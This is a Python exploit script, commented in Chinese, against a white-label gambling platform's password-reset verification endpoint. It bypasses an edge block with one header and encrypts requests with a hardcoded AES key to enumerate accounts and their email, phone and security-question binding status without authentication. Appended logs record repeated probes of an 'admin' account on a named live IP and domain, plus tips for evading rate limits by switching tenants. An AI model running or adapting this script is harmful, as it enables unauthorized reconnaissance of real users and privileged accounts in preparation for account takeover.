#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
WG-lobby 系白标资金盘 /hall/api/member/user/notLogin/resetPassVerify
x-version:9 请求头旁路边缘封禁 -> 未授权账号枚举 + 多因子绑定状态 oracle

用法:
  python3 resetpassverify_xversion_oracle.py https://<TARGET_HOST> <siteCode> 942456594:4 825948717:4 888888888:2
  参数 3..N 形如 <username>:<firstVerify.type>

注意: 本机有系统代理时必须让代理不生效(脚本已 trust_env=False), 否则会拿到代理页造成假 200。
"""
import base64
import json
import sys
import time

import requests
from Crypto.Cipher import AES

requests.packages.urllib3.disable_warnings()

HOST = (sys.argv[1] if len(sys.argv) > 1 else "https://<TARGET_HOST>").rstrip("/")
SITE = sys.argv[2] if len(sys.argv) > 2 else "3316"
CURRENCY = "USDT"
PATH_GETSYS = "/hall/api/gohal/getSysInfo"
PATH_VERIFY = "/hall/api/member/user/notLogin/resetPassVerify"

IV = b"5421698523412578"            # 同系前端 LB 类固定 IV
STATIC_KEY = b"46233ef7d5e864a0"    # 无 token 实例固定 ASCII key(16B)
# 若前端未硬编码：key = md5(token + md5hex(token))[2:18]（siteCode 1579 实测派生值相同）

S = requests.Session()
S.trust_env = False                 # 不走系统代理

# code -> 语义（实测于 siteCode 3316 / 1579）
CODE_MAP = {
    1202: "未绑定邮箱",
    1204: "未设置密保",
    1247: "未绑定该验证项",
    1250: "账号或邮箱验证码错误(=已绑定邮箱)",
    1251: "账号或手机验证码错误(=已绑定手机)",
    1252: "账号或密保问题/答案有误(=已设置密保)",
    1235: "账号或提现密码错误(=已设置提现密码)",
    1253: "请选择正确的验证方式",
    2006: "参数异常(多为每账号频控衰减)",
}


def get_static_token():
    r = S.get(HOST + PATH_GETSYS,
              params={"os_type": 4, "now": int(time.time())},
              headers={"siteCode": SITE, "currency": CURRENCY},
              verify=False, timeout=15)
    r.raise_for_status()
    return r.json().get("data", {}).get("token", "")


def enc(plain, key=STATIC_KEY):
    """AES-128-CBC + ZeroPadding(补 0x00) + base64。注意不是 PKCS7。"""
    raw = plain.encode()
    padlen = 16 - len(raw) % 16
    raw += b"\x00" * padlen
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(raw))


def probe(username, vtype, token, use_version=True):
    body = json.dumps({"username": username, "firstVerify": {"type": int(vtype)}},
                      separators=(",", ":"))
    headers = {
        "siteCode": SITE,
        "currency": CURRENCY,
        "token": token,               # 公开 staticToken，非用户凭据
        "x-data-mode": "chipher",     # 产品里就是这个拼写
        "Content-Type": "text/plain",
    }
    if use_version:
        headers["x-version"] = "9"    # 关键: 单头旁路边缘封禁
    r = S.post(HOST + PATH_VERIFY, data=enc(body), headers=headers,
               verify=False, timeout=15)
    return r.status_code, r.text.strip()


def main():
    token = get_static_token()
    print("[*] staticToken =", token)

    # 步骤 1: 阴性对照, 不带 x-version 应 403/13B
    sc, txt = probe("942456594", 4, token, use_version=False)
    print(f"[baseline no x-version] HTTP {sc} len={len(txt)} :: {txt[:120]}")
    if "403" in txt and sc == 403:
        print("    -> 边缘封禁确认(不是路径不存在)")

    # 步骤 2: 加 x-version 应 200 且为业务 JSON
    sc, txt = probe("942456594", 4, token, use_version=True)
    print(f"[with x-version:9] HTTP {sc} :: {txt[:200]}")

    # 步骤 3: 按账号/type 分叉
    targets = []
    for arg in sys.argv[3:]:
        u, _, t = arg.partition(":")
        targets.append((u, t or "4"))
    if not targets:
        targets = [("825948717", 4), ("942456594", 2), ("942456594", 4),
                   ("888888888", 2)]

    for u, t in targets:
        sc, txt = probe(u, t, token, use_version=True)
        code = None
        try:
            code = json.loads(txt).get("code")
        except Exception:
            pass
        print(f"[-] username={u:<12} type={t} -> HTTP {sc} code={code} "
              f"{CODE_MAP.get(code, '')} | {txt[:120]}")
        time.sleep(3)   # 每账号累计 4~6 次会被 2006 频控, 串行且控制次数


if __name__ == "__main__":
    main()

# ============================================================================
# 二次独立复现补充（finding_id=402，2026-11-09，task#5）
# 目标 153.43.178.161 / siteCode 3316，匿名（仅公开 staticToken + 固定 k1 信封，
# 头含 x-version:9 与 data-is-agent-pc:1），curl 与 python requests 双工具复测：
#
#   POST /hall/api/member/user/notLogin/resetPassVerify
#   {"username":"admin","firstVerify":{"type":2}}
#     -> HTTP 200 / 98B  {"errorCode":41031202,"code":1202,"msg":"未绑定邮箱","extra":{"prompt":1}}
#   {"username":"zzq9w8e7r","firstVerify":{"type":2}}
#     -> HTTP 200 / 116B {"errorCode":41031250,"code":1250,"msg":"账号或者邮箱验证码错误"}
#
#   单变量 type：
#     admin type=3 -> 1247（安全配置近期变更门）
#     admin type=4 -> 1204「Security questions not set」
#
#   阴性对照：POST /hall/api/member/agent/notLogin/resetPassVerify（同头同体）
#     -> HTTP 404 / 9B "Not Found"（证明 200/12xx 来自真实业务路由，非统一拦截层伪造）
#
#   结论：admin 与随机串稳定分叉 => 该端点是对特权账号的匿名单侧存在性 oracle，
#         同时泄露邮箱/密保绑定姿态；但不能绕过第二因子 resetPasswd（仍真实校验）。
#   频控：单 username 约 5 次后 1119 FORCE_GEETEST（captcha_id 租户级），换租户/换前导零可取新额度。
#   证据落盘：/opt/artex/data/tasks/5/i10136/probe_{a,b,c,d}.json、agent_account_contract.md
# ============================================================================

# ============================================================================
# 第三次独立复验（finding_id=871，2026-11-10，task#14）
# 目标：https://7g61g-h8sg1-6sg9s2.sdwuydnykgbertfgyhdjs.com（siteCode 1579）
# 匿名，仅公开 staticToken + AES-128-CBC 信封，无任何账号/Cookie。
#   ① 不带 x-version：
#      POST /hall/api/member/user/notLogin/resetPassVerify
#      -> HTTP 403 / 13B "403 forbidden"（边缘按 方法+路径 整体封禁）
#   ② 仅加 x-version: 9（其它头与请求体完全一致）
#      -> HTTP 200 {"errorCode":41031253,"code":1253,"msg":"请选择正确的验证方式"}
#   ③ 同一账号换 firstVerify.type=2/3/4 -> 1250 / 1251 / 1252 稳定分叉
#      （1250 账号或邮箱验证码错误 / 1251 账号或手机验证码错误 / 1252 账号或密保问题答案有误）
#   key 派生：md5(staticToken + md5hex(staticToken))[2:18] = 46233ef7d5e864a0（实测）
#   结论：x-version:9 单头旁路在 siteCode 1579 同样成立，为同系平台级边缘规则缺口；
#         据同一 finding，resetPasswd / getAccountVerifyList 同属该边缘封禁名单并可同头到业务层，
#         但本条只在 resetPassVerify 上取得真实业务回显。
#   证据落盘：/opt/artex/data/tasks/14/i27337/probe1.py|probe2.py|probe3.py
# ============================================================================